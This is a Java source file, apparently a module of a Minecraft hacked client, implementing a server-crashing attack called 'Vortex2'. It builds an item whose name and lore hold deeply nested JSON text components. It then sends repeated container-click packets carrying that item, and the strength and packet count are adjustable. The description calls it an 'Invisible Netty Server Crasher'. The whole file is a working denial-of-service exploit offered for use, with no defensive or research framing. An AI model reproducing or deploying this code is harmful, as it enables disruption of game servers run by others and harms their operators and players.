package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataCustomName;
import us.whitedev.protocol.components.data.impl.DataLore;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

public class Vortex2 implements Crasher {
    private static final String METHOD_NAME = "Vortex2";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int power = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            Int2ObjectMap<us.whitedev.protocol.components.objects.ItemStack> itemMap = new Int2ObjectOpenHashMap<>();
            us.whitedev.protocol.components.objects.ItemStack itemStack =
                    new us.whitedev.protocol.components.objects.ItemStack(1, 1, getDataComponents(type, power));
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10,
                    PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                    itemStack, itemMap), packets);
        } else {
            Int2ObjectMap<ItemStack> itemMap = new Int2ObjectOpenHashMap<>();
            ItemStack itemStack = new ItemStack(Items.CHERRY_CHEST_BOAT);
            itemStack.setNbt(getNBTComponents(type, power));
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, itemStack, itemMap));
        }

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private DataComponents getDataComponents(String type, int power) {
        String dotExtra = "{" + "\"extra\":[{".repeat(power) + "\"text\":\".\"}],".repeat(power) + "\"text\":\".\"}";
        String keyBindExtra = "{" + "\"extra\":[{".repeat(power) + "\"keybind\":\"\"}],".repeat(power) + "\"keybind\":\"\"}";
        DataComponents components = new DataComponents();
        List<NbtCompound> itemLore = new ArrayList<>();
        switch (type) {
            case "default" -> {
                NbtCompound keyBindComp = bypassHelper.convert(keyBindExtra);
                itemLore.add(keyBindComp);
                components.put(new DataCustomName(keyBindComp));
                components.put(new DataLore(itemLore));
            }
            case "boost" -> {
                NbtCompound dotExtraComp = bypassHelper.convert(dotExtra);
                for (int i = 0; i < 4; ++i) itemLore.add(dotExtraComp);
                components.put(new DataCustomName(dotExtraComp));
                components.put(new DataLore(itemLore));
            }
        }
        return components;
    }

    private NbtCompound getNBTComponents(String type, int power) {
        String dotExtra = "{" + "\"extra\":[{".repeat(power) + "\"text\":\".\"}],".repeat(power) + "\"text\":\".\"}";
        String keyBindExtra = "{" + "\"extra\":[{".repeat(power) + "\"keybind\":\"\"}],".repeat(power) + "\"keybind\":\"\"}";
        NbtCompound display = new NbtCompound();
        NbtCompound comp = new NbtCompound();
        NbtList lore = new NbtList();
        switch (type) {
            case "default" -> {
                lore.add(NbtString.of(keyBindExtra));
                display.put("Name", NbtString.of(keyBindExtra));
                display.put("Lore", lore);
                comp.put("display", display);
            }
            case "boost" -> {
                NbtString loreLine = NbtString.of(dotExtra);
                for (int i = 0; i < 4; ++i) lore.add(loreLine);
                display.put("Name", NbtString.of(dotExtra));
                display.put("Lore", lore);
                comp.put("display", display);
            }
        }
        return comp;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], power[10], type[default]"; }
    @Override public String getDescription() { return "Invisible Netty Server Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Power", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Default","Boost"})
        );
    }
}
